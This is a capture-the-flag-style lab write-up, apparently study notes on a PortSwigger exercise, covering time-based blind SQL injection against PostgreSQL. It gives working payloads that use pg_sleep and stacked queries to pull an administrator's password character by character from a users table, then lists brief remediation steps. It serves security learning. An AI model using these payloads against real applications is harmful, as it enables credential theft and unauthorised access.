# Lab: Blind SQL Injection with Time Delays and Information Retrieval

**Category:** SQL Injection
**Difficulty:** Practitioner
**Lab link:** [Blind SQL injection with time delays and information retrieval](https://portswigger.net/web-security/sql-injection/blind/lab-time-delays-info-retrieval)

## Overview

The `TrackingId` cookie is vulnerable to blind SQL injection on a PostgreSQL database. No content or error difference is visible. The only signal is response time — a deliberate delay via `pg_sleep()` on true conditions allows character-by-character extraction of the administrator's password.

## Key Concepts

- **Time-based blind injection:** `pg_sleep(N)` causes the database to pause for N seconds. When the response takes longer than expected, the condition was true.
- **PostgreSQL stacked queries:** PostgreSQL supports multiple statements separated by `;`, allowing `SELECT CASE WHEN ... THEN pg_sleep(5) ELSE pg_sleep(0) END` as a stacked query.
- **Timing threshold:** A delay of 5+ seconds distinguishes true from false (network jitter considered).

## Attack Flow

### Step 1 — Confirm time-delay works

```
'; SELECT pg_sleep(5)--
```
Response takes ~5 seconds → PostgreSQL confirmed.

### Step 2 — Conditional time delay

```
'; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--   ← delay
'; SELECT CASE WHEN (1=2) THEN pg_sleep(5) ELSE pg_sleep(0) END--   ← no delay
```

### Step 3 — Extract password

```
'; SELECT CASE WHEN (SUBSTRING(password,1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END FROM users WHERE username='administrator'--
```

Delay → character matches; no delay → try next.

### Step 4 — Log in as administrator

Assemble the 20-character password — lab solved.

## Remediation

- Use parameterised queries.
- Restrict stacked query execution at the database driver level.
